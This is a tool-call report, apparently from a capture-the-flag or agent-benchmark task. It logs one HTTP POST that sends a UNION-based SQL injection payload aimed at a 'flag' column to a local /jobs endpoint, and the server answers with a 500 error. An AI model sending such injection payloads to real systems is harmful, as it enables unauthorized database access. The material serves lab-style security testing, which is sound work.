# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EQckSl17el2c88uT0HyWtV4LOu

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "\" UNION SELECT 1,''flag'',3,4 -- "}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (274 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 48

{"job_type": "\" UNION SELECT 1,'flag',3,4 -- "}
[info] remote 127.0.0.1:8000 is open
[info] dns: 212ns, connect: 155.889µs, server: 1.787069ms, total: 2.477038ms
[info] response: HTTP/1.1 500 Internal Server Error (body size: 21)
[info] request packet [size:274] saved to /home/djx/yakit-projects/temp/http-request-3726299732.txt
[info] response packet [size:174] saved to /home/djx/yakit-projects/temp/http-response-4177919977.txt
[info] response packet (174 bytes):
HTTP/1.1 500 Internal Server Error
date: Sat, 30 May 2026 04:12:55 GMT
server: uvicorn
content-type: text/plain; charset=utf-8
Content-Length: 21

Internal Server Error
``````````

## STDERR

(empty)
